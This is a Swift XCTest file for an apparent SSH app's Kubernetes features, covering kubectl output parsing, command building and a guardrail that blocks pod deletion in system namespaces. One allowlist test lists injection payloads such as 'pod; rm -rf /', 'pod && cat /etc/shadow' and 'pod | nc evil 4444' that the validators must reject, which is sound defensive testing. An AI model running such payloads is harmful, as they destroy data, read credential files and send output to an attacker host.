import XCTest
import SwiftUI
@testable import ApexCore
@testable import ApexSSH
@testable import ApexUI

/// v1.33.0: Agentless Kubernetes Pod Operations, Security Allowlists & Kube-System Guardrail Tests.
final class V33KubernetesOpsTests: XCTestCase {

    // MARK: - Mock SSH Session

    private final class MockK8sSSHSession: SSHSessionProtocol, @unchecked Sendable {
        let session: Session
        private let lock = NSLock()
        private var _state: SSHConnectionState
        private var _executedCommands: [String] = []
        private let handler: @Sendable (String) -> SSHCommandResult

        var connectionState: SSHConnectionState {
            lock.withLock { _state }
        }

        var executedCommands: [String] {
            lock.withLock { _executedCommands }
        }

        init(
            connected: Bool = true,
            handler: @escaping @Sendable (String) -> SSHCommandResult
        ) {
            self.session = Session(name: "k8s-node", host: "10.0.10.5", username: "ops")
            self._state = connected ? .connected : .disconnected
            self.handler = handler
        }

        func connect() async throws { lock.withLock { _state = .connected } }
        func disconnect() async { lock.withLock { _state = .disconnected } }
        func sendInput(_ data: Data) async throws {}
        func resizeTerminal(columns: Int, rows: Int) async throws {}
        func listDirectory(path: String) async throws -> [SFTPItem] { [] }
        func downloadFile(remotePath: String, localURL: URL, progress: @Sendable @escaping (Double) -> Void) async throws {}
        func uploadFile(localURL: URL, remotePath: String, progress: @Sendable @escaping (Double) -> Void) async throws {}

        func executeCommandWithResult(_ command: String) async throws -> SSHCommandResult {
            lock.withLock { _executedCommands.append(command) }
            return handler(command)
        }

        func setOutputHandler(_ handler: @Sendable @escaping (Data) -> Void) {}
        func setMetricsHandler(_ handler: @Sendable @escaping (ServerMetricsSnapshot) -> Void) {}
        func setDirectoryChangeHandler(_ handler: @Sendable @escaping (String) -> Void) {}
    }

    // MARK: - 1. Pod, Namespace & Context Parsing

    func testPodCustomColumnsAndTabParsing() {
        let fixedNow = ISO8601DateFormatter().date(from: "2026-12-08T12:00:00Z")!

        let customColumnsOutput = """
        NAMESPACE   NAME                     PHASE     READY        RESTARTS   NODE       IP             CREATED                CONTAINERS
        production  api-gateway-7d9f8c-abc12 Running   true,true    0,2        worker-01  10.244.1.18    2026-12-08T09:00:00Z   nginx,envoy-proxy
        kube-system coredns-5d78c9869d-x9q2z Running   true         0          master-01  10.244.0.4     2026-12-06T12:00:00Z   coredns
        staging     worker-crash-0           CrashLoopBackOff false 5          worker-02  <none>         2026-12-08T11:45:00Z   worker
        """

        let pods = KubernetesCommandBuilder.parsePodsOutput(customColumnsOutput, now: fixedNow)
        XCTAssertEqual(pods.count, 3)

        XCTAssertEqual(pods[0].namespace, "production")
        XCTAssertEqual(pods[0].name, "api-gateway-7d9f8c-abc12")
        XCTAssertEqual(pods[0].phase, "Running")
        XCTAssertTrue(pods[0].isRunning)
        XCTAssertEqual(pods[0].ready, "2/2")
        XCTAssertEqual(pods[0].restarts, 2)
        XCTAssertEqual(pods[0].nodeName, "worker-01")
        XCTAssertEqual(pods[0].podIP, "10.244.1.18")
        XCTAssertEqual(pods[0].age, "3h")
        XCTAssertEqual(pods[0].containers, ["nginx", "envoy-proxy"])
        XCTAssertTrue(pods[0].hasMultipleContainers)
        XCTAssertFalse(pods[0].isInProtectedNamespace)

        XCTAssertEqual(pods[1].namespace, "kube-system")
        XCTAssertEqual(pods[1].age, "2d")
        XCTAssertTrue(pods[1].isInProtectedNamespace)

        XCTAssertEqual(pods[2].phaseKind, .failed)
        XCTAssertEqual(pods[2].ready, "0/1")
        XCTAssertEqual(pods[2].restarts, 5)
        XCTAssertEqual(pods[2].podIP, "—")
        XCTAssertEqual(pods[2].age, "15m")

        // Tab-separated format (with and without header)
        let tabOutput = """
        NAMESPACE\tNAME\tPHASE\tREADY\tRESTARTS\tNODE\tIP\tAGE\tCONTAINERS
        default\tweb-0\tRunning\t1/1\t1 (4m ago)\tnode-a\t10.244.2.9\t4d\tweb
        default\tjob-init\tPending\t0/2\t0\t<none>\t<none>\t30s\tinit,app
        """
        let tabPods = KubernetesCommandBuilder.parsePodsOutput(tabOutput, now: fixedNow)
        XCTAssertEqual(tabPods.count, 2)
        XCTAssertEqual(tabPods[0].restarts, 1)
        XCTAssertEqual(tabPods[0].containers, ["web"])
        XCTAssertEqual(tabPods[1].phaseKind, .pending)
        XCTAssertEqual(tabPods[1].nodeName, "—")
        XCTAssertEqual(tabPods[1].containers, ["init", "app"])
    }

    func testStandardWideKubectlOutputParsing() {
        let wideOutput = """
        NAME                     READY   STATUS             RESTARTS      AGE   IP            NODE
        redis-master-0           1/1     Running            0             6d    10.244.3.10   node-3
        payments-worker-abc      0/1     ImagePullBackOff   3 (12m ago)   18m   10.244.3.11   node-4
        """
        let pods = KubernetesCommandBuilder.parsePodsOutput(wideOutput, defaultNamespace: "payments")
        XCTAssertEqual(pods.count, 2)
        XCTAssertEqual(pods[0].namespace, "payments")
        XCTAssertEqual(pods[0].name, "redis-master-0")
        XCTAssertEqual(pods[0].podIP, "10.244.3.10")
        XCTAssertEqual(pods[0].nodeName, "node-3")
        XCTAssertEqual(pods[1].restarts, 3)
        XCTAssertEqual(pods[1].phaseKind, .failed)
    }

    func testContextsAndNamespacesParsing() {
        let contextsOutput = """
        CURRENT   NAME                                              CLUSTER           AUTHINFO          NAMESPACE
        *         arn:aws:eks:us-east-1:123456:cluster/prod-eks     prod-eks-cluster  eks-admin         production
                  staging-cluster                                   staging           staging-user      staging
                  docker-desktop                                    docker-desktop    docker-desktop
        """
        let contexts = KubernetesCommandBuilder.parseContextsOutput(contextsOutput)
        XCTAssertEqual(contexts.count, 3)
        XCTAssertTrue(contexts[0].isCurrent)
        XCTAssertEqual(contexts[0].name, "arn:aws:eks:us-east-1:123456:cluster/prod-eks")
        XCTAssertEqual(contexts[0].namespace, "production")
        XCTAssertFalse(contexts[1].isCurrent)
        XCTAssertEqual(contexts[1].name, "staging-cluster")
        XCTAssertEqual(contexts[1].namespace, "staging")
        XCTAssertEqual(contexts[2].name, "docker-desktop")
        XCTAssertEqual(contexts[2].namespace, "")

        let nsOutput = """
        NAME              STATUS   AGE
        default           Active   90d
        kube-system       Active   90d
        namespace/production
        staging
        """
        let namespaces = KubernetesCommandBuilder.parseNamespacesOutput(nsOutput)
        XCTAssertEqual(namespaces, ["default", "kube-system", "production", "staging"])
    }

    // MARK: - 2. Strict Command Injection Blocking

    func testStrictAllowlistBlocksShellInjection() {
        XCTAssertTrue(KubernetesCommandBuilder.isValidNamespaceName("production"))
        XCTAssertTrue(KubernetesCommandBuilder.isValidNamespaceName("kube-system"))
        XCTAssertTrue(KubernetesCommandBuilder.isValidPodName("api-v2.worker-0"))
        XCTAssertTrue(KubernetesCommandBuilder.isValidContainerName("envoy-proxy"))
        XCTAssertTrue(KubernetesCommandBuilder.isValidContextName("arn:aws:eks:us-west-2:12345:cluster/prod"))

        let payloads = [
            "pod; rm -rf /",
            "$(whoami)",
            "`id`",
            "pod && cat /etc/shadow",
            "pod | nc evil 4444",
            "-n",
            "--all-namespaces",
            "../etc/passwd",
            "pod\nid",
            "pod name",
            "pod'quote"
        ]

        for bad in payloads {
            XCTAssertFalse(KubernetesCommandBuilder.isValidNamespaceName(bad), "Namespace should reject: \(bad)")
            XCTAssertFalse(KubernetesCommandBuilder.isValidPodName(bad), "Pod should reject: \(bad)")
            XCTAssertFalse(KubernetesCommandBuilder.isValidContainerName(bad), "Container should reject: \(bad)")
            XCTAssertFalse(KubernetesCommandBuilder.isValidContextName(bad), "Context should reject: \(bad)")

            XCTAssertNil(KubernetesCommandBuilder.logsCommand(pod: bad, namespace: "default"))
            XCTAssertNil(KubernetesCommandBuilder.logsCommand(pod: "api-0", namespace: bad))
            XCTAssertNil(KubernetesCommandBuilder.logsCommand(pod: "api-0", namespace: "default", container: bad))
            XCTAssertNil(KubernetesCommandBuilder.logsCommand(pod: "api-0", namespace: "default", context: bad))
            XCTAssertNil(KubernetesCommandBuilder.execCommand(pod: bad, namespace: "default"))
            XCTAssertNil(KubernetesCommandBuilder.execCommand(pod: "api-0", namespace: bad))
            XCTAssertNil(KubernetesCommandBuilder.execCommand(pod: "api-0", namespace: "default", container: bad))
            XCTAssertNil(KubernetesCommandBuilder.deletePodCommand(pod: bad, namespace: "default"))
            XCTAssertNil(KubernetesCommandBuilder.restartPodCommand(pod: "api-0", namespace: bad))
            XCTAssertNil(KubernetesCommandBuilder.listPodsCommand(context: bad, namespace: "default"))
            XCTAssertNil(KubernetesCommandBuilder.listPodsCommand(namespace: bad))
        }

        XCTAssertNil(KubernetesCommandBuilder.execCommand(pod: "api-0", namespace: "default", shell: "/bin/sh;id"))
        XCTAssertNil(KubernetesCommandBuilder.execCommand(pod: "api-0", namespace: "default", shell: "../sh"))
    }

    // MARK: - 3. Multi-Container Exec & Logs Command Building

    func testMultiContainerLogsAndExecCommandBuilding() {
        let logsCmd = KubernetesCommandBuilder.logsCommand(
            pod: "api-gateway-0",
            namespace: "production",
            context: "prod-eks",
            container: "envoy-proxy",
            tail: 200
        )
        XCTAssertEqual(
            logsCmd,
            "kubectl --context 'prod-eks' logs --tail=200 -n 'production' 'api-gateway-0' -c 'envoy-proxy' 2>&1"
        )

        let prevLogsCmd = KubernetesCommandBuilder.logsCommand(
            pod: "api-gateway-0",
            namespace: "production",
            container: "app",
            tail: 500,
            follow: false,
            previous: true
        )
        XCTAssertEqual(
            prevLogsCmd,
            "kubectl logs --tail=500 -p -n 'production' 'api-gateway-0' -c 'app' 2>&1"
        )

        let execCmd = KubernetesCommandBuilder.execCommand(
            pod: "api-gateway-0",
            namespace: "production",
            context: "prod-eks",
            container: "envoy-proxy"
        )
        XCTAssertEqual(
            execCmd,
            "kubectl --context 'prod-eks' exec -it -n 'production' 'api-gateway-0' -c 'envoy-proxy' -- /bin/sh -c 'command -v bash >/dev/null 2>&1 && exec bash || exec sh'"
        )

        let singleExecCmd = KubernetesCommandBuilder.execCommand(
            pod: "redis-0",
            namespace: "default"
        )
        XCTAssertEqual(
            singleExecCmd,
            "kubectl exec -it -n 'default' 'redis-0' -- /bin/sh -c 'command -v bash >/dev/null 2>&1 && exec bash || exec sh'"
        )
    }

    // MARK: - 4. Protected System Namespace Guardrail (kube-system)

    func testKubeSystemProtectedNamespaceGuardrail() async {
        let mock = MockK8sSSHSession { _ in
            SSHCommandResult(stdout: "unexpected execution", stderr: "", exitCode: 0, durationMs: 1)
        }

        for protectedNS in ["kube-system", "kube-public", "kube-node-lease", "KUBE-SYSTEM"] {
            XCTAssertTrue(KubernetesCommandBuilder.isProtectedSystemNamespace(protectedNS))
            XCTAssertNil(KubernetesCommandBuilder.deletePodCommand(pod: "coredns-0", namespace: protectedNS))
            XCTAssertNil(KubernetesCommandBuilder.restartPodCommand(pod: "coredns-0", namespace: protectedNS))

            let deleteResult = await KubernetesOperations.deletePod(
                client: mock,
                pod: "coredns-0",
                namespace: protectedNS
            )
            XCTAssertFalse(deleteResult.succeeded)
            XCTAssertTrue(deleteResult.blockedByGuardrail)

            let restartResult = await KubernetesOperations.restartPod(
                client: mock,
                pod: "coredns-0",
                namespace: protectedNS
            )
            XCTAssertFalse(restartResult.succeeded)
            XCTAssertTrue(restartResult.blockedByGuardrail)
        }

        // Guardrail must never execute SSH commands for blocked namespaces
        XCTAssertTrue(mock.executedCommands.isEmpty)

        // Read-only logs and exec remain permitted on kube-system
        XCTAssertNotNil(KubernetesCommandBuilder.logsCommand(pod: "coredns-0", namespace: "kube-system", tail: 200))
        XCTAssertNotNil(KubernetesCommandBuilder.execCommand(pod: "coredns-0", namespace: "kube-system"))

        // Non-system namespaces allow delete/restart
        XCTAssertEqual(
            KubernetesCommandBuilder.deletePodCommand(pod: "api-0", namespace: "production"),
            "kubectl delete pod -n 'production' 'api-0' 2>&1"
        )
        XCTAssertEqual(
            KubernetesCommandBuilder.restartPodCommand(pod: "api-0", namespace: "production"),
            "kubectl delete pod -n 'production' 'api-0' --wait=false 2>&1"
        )
        let okDelete = await KubernetesOperations.deletePod(client: mock, pod: "api-0", namespace: "production")
        XCTAssertTrue(okDelete.succeeded)
        XCTAssertFalse(okDelete.blockedByGuardrail)
        XCTAssertEqual(mock.executedCommands.count, 1)
    }

    // MARK: - 5. Graceful No-Kubectl, No-Kubeconfig & Disconnected Fallback

    func testNoKubectlAndNoKubeconfigGracefulFallback() async {
        let disconnected = MockK8sSSHSession(connected: false) { _ in
            SSHCommandResult(stdout: "", stderr: "", exitCode: 0, durationMs: 0)
        }
        let discResult = await KubernetesOperations.discover(client: disconnected)
        XCTAssertFalse(discResult.isAvailable)
        XCTAssertEqual(discResult.unavailableReason, .disconnected)

        let nilResult = await KubernetesOperations.discover(client: nil)
        XCTAssertFalse(nilResult.isAvailable)
        XCTAssertEqual(nilResult.unavailableReason, .disconnected)

        let noKubectlClient = MockK8sSSHSession { _ in
            SSHCommandResult(stdout: KubernetesCommandBuilder.noKubectlSentinel, stderr: "", exitCode: 0, durationMs: 2)
        }
        let noKubectlDiscovery = await KubernetesOperations.discover(client: noKubectlClient)
        XCTAssertFalse(noKubectlDiscovery.isAvailable)
        XCTAssertEqual(noKubectlDiscovery.unavailableReason, .kubectlNotInstalled)
        XCTAssertTrue(noKubectlDiscovery.contexts.isEmpty)
        XCTAssertTrue(noKubectlDiscovery.namespaces.isEmpty)

        let noKubeconfigClient = MockK8sSSHSession { _ in
            SSHCommandResult(stdout: KubernetesCommandBuilder.noKubeconfigSentinel, stderr: "", exitCode: 0, durationMs: 2)
        }
        let noCfgDiscovery = await KubernetesOperations.discover(client: noKubeconfigClient)
        XCTAssertFalse(noCfgDiscovery.isAvailable)
        XCTAssertEqual(noCfgDiscovery.unavailableReason, .noKubeconfig)

        let missingBinaryPodsClient = MockK8sSSHSession { _ in
            SSHCommandResult(stdout: "", stderr: "bash: kubectl: command not found", exitCode: 127, durationMs: 1)
        }
        let podsFallback = await KubernetesOperations.fetchPods(client: missingBinaryPodsClient, allNamespaces: true)
        XCTAssertTrue(podsFallback.pods.isEmpty)
        XCTAssertEqual(podsFallback.unavailableReason, .kubectlNotInstalled)
    }

    // MARK: - 6. End-to-End Discovery, Pod Listing, Log Streaming & UI Instantiation

    @MainActor
    func testEndToEndOperationsLiveLogStreamAndViewInstantiation() async {
        let mock = MockK8sSSHSession { cmd in
            if cmd.contains(KubernetesCommandBuilder.noKubectlSentinel) {
                return SSHCommandResult(
                    stdout: "\(KubernetesCommandBuilder.kubectlAvailableSentinel)\nClient Version: v1.31.2",
                    stderr: "",
                    exitCode: 0,
                    durationMs: 3
                )
            }
            if cmd.contains("kubectl config get-contexts") {
                return SSHCommandResult(
                    stdout: "*\tprod-ctx\tprod-cluster\tadmin\tproduction\n",
                    stderr: "",
                    exitCode: 0,
                    durationMs: 2
                )
            }
            if cmd.contains("get namespaces") {
                return SSHCommandResult(
                    stdout: "default\nproduction\nkube-system\n",
                    stderr: "",
                    exitCode: 0,
                    durationMs: 2
                )
            }
            if cmd.contains("get pods") {
                return SSHCommandResult(
                    stdout: "production\tweb-0\tRunning\t1/1\t0\tnode-1\t10.244.1.2\t2h\tnginx,sidecar\n",
                    stderr: "",
                    exitCode: 0,
                    durationMs: 3
                )
            }
            if cmd.contains("kubectl") && cmd.contains("logs") {
                return SSHCommandResult(
                    stdout: "2026-12-08T10:00:00Z INFO server listening on :8080",
                    stderr: "",
                    exitCode: 0,
                    durationMs: 2
                )
            }
            return SSHCommandResult(stdout: "", stderr: "", exitCode: 0, durationMs: 1)
        }

        let discovery = await KubernetesOperations.discover(client: mock)
        XCTAssertTrue(discovery.isAvailable)
        XCTAssertEqual(discovery.clientVersion, "Client Version: v1.31.2")
        XCTAssertEqual(discovery.contexts.map(\.name), ["prod-ctx"])
        XCTAssertEqual(discovery.namespaces, ["default", "production", "kube-system"])

        let podsResult = await KubernetesOperations.fetchPods(client: mock, context: "prod-ctx", namespace: "production")
        XCTAssertEqual(podsResult.pods.count, 1)
        XCTAssertEqual(podsResult.pods[0].containers, ["nginx", "sidecar"])

        // Live pod log streaming emits initial snapshot cleanly
        let stream = KubernetesOperations.streamPodLogs(
            client: mock,
            pod: "web-0",
            namespace: "production",
            context: "prod-ctx",
            container: "nginx",
            tail: 200,
            pollIntervalSeconds: 0.5
        )
        var firstChunk: KubernetesOperationResult?
        for await chunk in stream {
            firstChunk = chunk
            break
        }
        XCTAssertEqual(firstChunk?.succeeded, true)
        XCTAssertTrue(firstChunk?.output.contains("server listening on :8080") == true)

        // Verify SwiftUI views instantiate cleanly with callback wiring (without off-tree @State warnings)
        var capturedExecCommand: String?
        let opsView = KubernetesOpsView(
            sshClient: mock,
            searchText: "",
            onOpenPodShell: { cmd in capturedExecCommand = cmd }
        )
        let hostingOps = NSHostingView(rootView: opsView)
        hostingOps.layoutSubtreeIfNeeded()
        XCTAssertNil(capturedExecCommand)
        if let execCmd = KubernetesCommandBuilder.execCommand(
            pod: podsResult.pods[0].name,
            namespace: podsResult.pods[0].namespace,
            context: "prod-ctx",
            container: "nginx"
        ) {
            opsView.onOpenPodShell(execCmd)
        }
        XCTAssertEqual(
            capturedExecCommand,
            "kubectl --context 'prod-ctx' exec -it -n 'production' 'web-0' -c 'nginx' -- /bin/sh -c 'command -v bash >/dev/null 2>&1 && exec bash || exec sh'"
        )

        let logsSheet = KubernetesPodLogsSheet(
            pod: podsResult.pods[0],
            context: "prod-ctx",
            sshClient: mock
        )
        let hostingLogs = NSHostingView(rootView: logsSheet)
        hostingLogs.layoutSubtreeIfNeeded()
        XCTAssertEqual(logsSheet.pod.name, "web-0")
    }
}
